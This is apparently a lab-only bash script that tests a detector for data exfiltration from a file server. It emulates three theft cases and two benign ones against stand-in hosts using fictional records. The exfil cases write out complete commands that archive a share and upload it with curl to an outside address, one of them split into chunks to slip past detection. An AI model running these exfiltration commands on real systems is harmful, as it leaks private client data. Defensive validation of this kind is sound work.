#!/usr/bin/env bash
# validate_exfil.sh: LAB ONLY (disposable VM, root). A validation exercise for one blind spot:
# exfiltration from the file server. Emulates five cases with fictional data, captures traffic for each,
# and runs the candidate detection (flow_alert.py) on every capture. Output: ./validation/*.pcap + results.
set -euo pipefail
cd "$(dirname "$0")" || exit 1
L=/srv/examplevet/lab13; V=$PWD/validation
ip netns del c2 2>/dev/null || true; rm -rf "$V" "$L"; mkdir -p "$V" "$L/share/records" "$L/share/scans"
# fictional client data: 40 small records and 30 incompressible 20 KB "scans"
for i in $(seq -w 1 40); do printf 'client C2%s\npet record (fictional)\n' "$i" > "$L/share/records/C2$i.txt"; done
for i in $(seq -w 1 30); do head -c 15000 /dev/urandom | base64 > "$L/share/scans/scan-$i.txt"; done
# lab network: this host 10.20.0.5; c2 namespace with .10 (unknown), .20 (offsite backup), .30 (cloud drive)
ip netns add c2; ip link add v-host type veth peer name v-c2 netns c2
ip addr add 10.20.0.5/24 dev v-host; ip link set v-host up; ip route add 198.51.100.0/24 dev v-host
for h in 10 20 30; do ip -n c2 addr add "198.51.100.$h/24" dev v-c2; done
ip -n c2 link set v-c2 up; ip -n c2 link set lo up; ip -n c2 route add 10.20.0.0/24 dev v-c2
ip netns exec c2 python3 sink_server.py 0.0.0.0 8000 & sink=$!; sleep 1
up() { curl -s --noproxy '*' -o /dev/null -T "$1" "http://$2:8000/$(basename "$1")"; }
case_run() {  # name expected command
  local name=$1 exp=$2; shift 2
  tcpdump -i v-host -nn -w "$V/$name.pcap" 'net 198.51.100.0/24' >/dev/null 2>&1 & local td=$!; sleep 1
  bash -c "$*"; sleep 1; kill "$td"; wait "$td" 2>/dev/null || true
  printf '\n== %s  (expected: %s) ==\n' "$name" "$exp"
  python3 flow_alert.py "$V/$name.pcap" || true
}
{
case_run exfil-direct  ALERT "tar czf /tmp/r.tgz -C $L/share . && $(declare -f up); up /tmp/r.tgz 198.51.100.10"
case_run offsite-backup quiet "tar czf /tmp/nightly.tgz -C $L share && $(declare -f up); up /tmp/nightly.tgz 198.51.100.20"
case_run exfil-chunked ALERT "tar czf /tmp/r.tgz -C $L/share . && cd /tmp && split -b 20k r.tgz part- && $(declare -f up); for f in /tmp/part-*; do up \$f 198.51.100.10; sleep 0.2; done; rm -f /tmp/part-*"
case_run update-check  quiet "curl -s --noproxy '*' -o /dev/null http://198.51.100.10:8000/version.txt || true"
case_run exfil-cloud   ALERT "tar czf /tmp/r.tgz -C $L/share . && $(declare -f up); up /tmp/r.tgz 198.51.100.30"
} | tee "$V/results.txt"
kill "$sink"; ip netns del c2; rm -rf "$L" /tmp/r.tgz /tmp/nightly.tgz
